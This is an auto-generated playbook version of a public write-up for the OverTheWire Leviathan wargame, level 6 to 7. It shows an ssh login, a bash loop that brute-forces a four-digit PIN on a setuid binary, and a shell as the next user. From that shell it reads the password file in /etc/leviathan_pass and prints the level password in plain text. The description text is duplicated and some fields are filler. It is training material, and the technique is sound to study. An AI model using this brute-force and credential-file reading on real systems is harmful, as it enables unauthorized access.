# Level6 >7

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A0E7B06C0C0574D4`
> Repository: beta-j/Leviathan-Wargame-Writeup
> Original path: Level6->7.md
> Source: https://github.com/beta-j/Leviathan-Wargame-Writeup/blob/88979db3d1d2c1be9d4734e752b06e4999503621/Level6->7.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Username: leviathan6 Password: <REDACTED_SECRET> We start off the challenge by logging in as Leviathan5 over ssh on Port 2223: A four digit code means a total of 10,000 total possible combinations (from 0000 to 9999), which would perhaps take a few hours to try one-by-one. But if we can put together a simple script, we should be able to try all the combinations in just a few seconds. When we run this executable, it will output all the different 4-digit combinations one by one as it attempts to use them with leviathan6 until it reaches combination 7123 and we are presented with a prompt Using the whoami command at this prompt we find that we now have shell access as leviathan7 ... nice! So now it's just a matter of looking inside /etc/leviathan_pass/leviathan7 for our next password:

## Concept

Username: leviathan6 Password: <REDACTED_SECRET> We start off the challenge by logging in as Leviathan5 over ssh on Port 2223: A four digit code means a total of 10,000 total possible combinations (from 0000 to 9999), which would perhaps take a few hours to try one-by-one. But if we can put together a simple script, we should be able to try all the combinations in just a few seconds. When we run this executable, it will output all the different 4-digit combinations one by one as it attempts to use them with leviathan6 until it reaches combination 7123 and we are presented with a prompt Using the whoami command at this prompt we find that we now have shell access as leviathan7 ... nice! So now it's just a matter of looking inside /etc/leviathan_pass/leviathan7 for our next password:

## Objective

Reproduce the documented solution for Level6 >7 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
ssh leviathan6@leviathan.labs.overthewire.org -p 2223
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** leviathan6@gibson:~$ ls -la
total 36
drwxr-xr-x  2 root       root        4096 Apr 10 14:23 .
drwxr-xr-x 83 root       root        4096 Apr 10 14:24 ..
-rw-r--r--  1 root       root         220 Mar 31  2024 .bash_logout
-rw-r--r--  1 root       root        3771 Mar 31  2024 .bashrc
-r-sr-x---  1 leviathan7 leviathan6 15036 Apr 10 14:23 leviathan6
-rw-r--r--  1 root       root         807 Mar 31  2024 .profile
leviathan6@gibson:~$ ./leviathan6
usage: ./leviathan6

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** leviathan6@gibson:~$ nano /tmp/pin_brute.sh

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
#!/bin/bash
for pin in {0000..9999};do
  echo $pin
  ~/leviathan6 $pin
done
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
leviathan6@gibson:~$ /tmp/pin_brute.sh
0000
Wrong
0001
Wrong
0002
Wrong
0003
Wrong
...
...
7119
Wrong
7120
Wrong
7121
Wrong
7122
Wrong
7123
$
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```bash
7122
Wrong
7123
whoami
leviathan7
cat /etc/leviathan_pass/leviathan7
qEs5Io5yM8
$
```

## Source

- Repository: `beta-j/Leviathan-Wargame-Writeup`
- Path: `Level6->7.md`
- Commit: `88979db3d1d2c1be9d4734e752b06e4999503621`
- URL: https://github.com/beta-j/Leviathan-Wargame-Writeup/blob/88979db3d1d2c1be9d4734e752b06e4999503621/Level6->7.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
